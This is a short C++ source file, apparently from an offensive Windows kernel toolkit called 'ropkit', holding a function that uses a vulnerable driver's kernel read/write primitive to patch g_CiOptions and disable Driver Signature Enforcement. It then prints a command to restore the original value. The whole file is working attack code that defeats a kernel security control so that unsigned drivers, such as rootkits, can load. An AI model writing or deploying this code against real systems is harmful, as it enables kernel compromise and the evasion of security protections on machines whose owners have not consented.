#include "dsedisable.h"
using namespace std;

void DisableDSE(VulnerableDriver& driver, const kerneloffsets& offsets){
	UINT64 block;
	driver.Read(&block, offsets.g_CiOptions, 0x8);
	UINT32 options = (UINT32)(block & 0xFFFFFFFF); //swap to real size

	if (options == 0) {
		printf("driver signing is already disabled!\n");
	}
	printf("Current settings: %lx\n", options);

	UINT64 patched = block & 0xFFFFFFFF00000000ull;
	driver.Write(offsets.g_CiOptions, patched);
	printf("Re-instate with:\n.\\ropkit.exe write %016llx %016llx\n", offsets.g_CiOptions, block);
}